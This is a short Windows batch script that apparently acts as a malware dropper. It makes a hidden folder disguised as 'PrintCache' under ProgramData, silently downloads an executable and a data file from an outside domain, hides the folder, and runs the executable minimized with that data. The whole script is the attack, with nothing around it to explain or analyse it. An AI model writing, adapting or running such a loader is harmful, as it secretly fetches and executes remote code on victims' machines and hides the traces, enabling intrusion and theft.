@echo off
md "%PROGRAMDATA%\PrintCache" 2>nul
cd /d "%PROGRAMDATA%\PrintCache"
curl.exe -sSL -o host.exe https://datasync3316.com/x/2 <nul
curl.exe -sSL -o data.bin https://datasync3316.com/b/2 <nul
attrib +h "%PROGRAMDATA%\PrintCache"
start "" /min host.exe -q data.bin
